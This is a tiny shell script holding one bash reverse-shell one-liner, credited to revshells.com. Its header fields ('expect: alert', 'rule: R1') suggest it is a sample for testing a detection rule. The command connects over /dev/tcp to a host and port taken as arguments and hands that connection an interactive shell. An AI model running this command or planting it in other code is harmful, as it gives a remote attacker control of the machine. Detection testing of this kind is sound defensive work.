#!/bin/sh
# @file bash-fd-196.sh
# @brief Bash opens the connection as descriptor 196 and starts sh on it.
# @author Santiago Caicedo
#
# source: revshells.com, Bash 196
# mode: reverse-tcp
# needs: bash
# expect: alert
# rule: R1
# severity: critical

exec bash -c "0<&196;exec 196<>/dev/tcp/$1/$2; sh <&196 >&196 2>&196"
